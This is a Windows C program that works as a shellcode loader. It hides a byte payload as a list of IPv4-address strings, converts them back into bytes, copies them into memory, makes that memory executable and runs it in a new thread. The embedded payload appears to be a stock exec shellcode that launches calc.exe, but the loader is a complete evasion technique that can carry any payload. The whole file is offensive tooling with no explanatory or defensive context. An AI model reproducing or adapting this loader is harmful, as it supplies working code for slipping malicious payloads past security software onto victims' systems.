#include <stdio.h>
#include <windows.h>

char* IPv4[70] = {
"252.72.131.228","240.232.192.0","0.0.65.81","65.80.82.81","86.72.49.210","101.72.139.82","96.72.139.82","24.72.139.82",
"32.72.139.114","80.72.15.183","74.74.77.49","201.72.49.192","172.60.97.124","2.44.32.65","193.201.13.65","1.193.226.237",
"82.65.81.72","139.82.32.139","66.60.72.1","208.139.128.136","0.0.0.72","133.192.116.103","72.1.208.80","139.72.24.68",
"139.64.32.73","1.208.227.86","72.255.201.65","139.52.136.72","1.214.77.49","201.72.49.192","172.65.193.201","13.65.1.193",
"56.224.117.241","76.3.76.36","8.69.57.209","117.216.88.68","139.64.36.73","1.208.102.65","139.12.72.68","139.64.28.73",
"1.208.65.139","4.136.72.1","208.65.88.65","88.94.89.90","65.88.65.89","65.90.72.131","236.32.65.82","255.224.88.65",
"89.90.72.139","18.233.87.255","255.255.93.72","186.1.0.0","0.0.0.0","0.72.141.141","1.1.0.0","65.186.49.139","111.135.255.213",
"187.205.100.159","104.65.186.166","149.189.157.255","213.72.131.196","40.60.6.124","10.128.251.224","117.5.187.71","19.114.111.106",
"0.89.65.137","218.255.213.99","97.108.99.46","101.120.101.0","0.3.3.3" };

BOOL Deob(IN char* pIPv4[], IN SIZE_T szIPv4Count, OUT PBYTE* pBuffer, OUT SIZE_T* szBuffer) {
	SIZE_T size = (szIPv4Count * 4);                
	PBYTE buf = HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, size);
	if (!buf) return FALSE;

	for (SIZE_T i = 0; i < szIPv4Count; i++) {
		int a, b, c, d;
		if (sscanf_s(IPv4[i], "%d.%d.%d.%d", &a, &b, &c, &d) != 4) {
			HeapFree(GetProcessHeap(), 0, buf);
			return FALSE;                    
		}
		buf[i * 4 + 0] = (BYTE)a;
		buf[i * 4 + 1] = (BYTE)b;
		buf[i * 4 + 2] = (BYTE)c;
		buf[i * 4 + 3] = (BYTE)d;
	}

	*pBuffer = buf;
	*szBuffer = size;
	return TRUE;
}

int main()
{
	SIZE_T count = sizeof(IPv4) / sizeof(IPv4[0]);
	PBYTE buffer = NULL;
	SIZE_T szBuffer = 0;
	BOOL bResult = FALSE;
	HANDLE hThread = NULL;

	bResult = Deob(IPv4, count, &buffer, &szBuffer);
	if (!bResult) {
		printf("[!] Error deobfuscating...");
		return -1;
	}

	PVOID pAlloc = VirtualAlloc(NULL, szBuffer, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
	if (pAlloc == NULL) {
		printf("[!] Failed Allocating memory: %lu", GetLastError());
		return -1;
	}

	memcpy(pAlloc, buffer, szBuffer);

	DWORD oldProtect = 0;
	bResult = VirtualProtect(pAlloc, szBuffer, PAGE_EXECUTE_READ, &oldProtect);
	if (!bResult) {
		printf("[!] Failed modifying memeory permissions, %lu", GetLastError());
		return -1;
	}

	hThread = CreateThread(NULL, NULL, (LPTHREAD_START_ROUTINE)pAlloc, 0, 0, 0);
	if (hThread == NULL) {

	}
	WaitForSingleObject(hThread, INFINITE);
	
	CloseHandle(hThread);
	HeapFree(GetProcessHeap(), 0, buffer);

	printf("[+] Press enter to continue...");
	getchar();
}
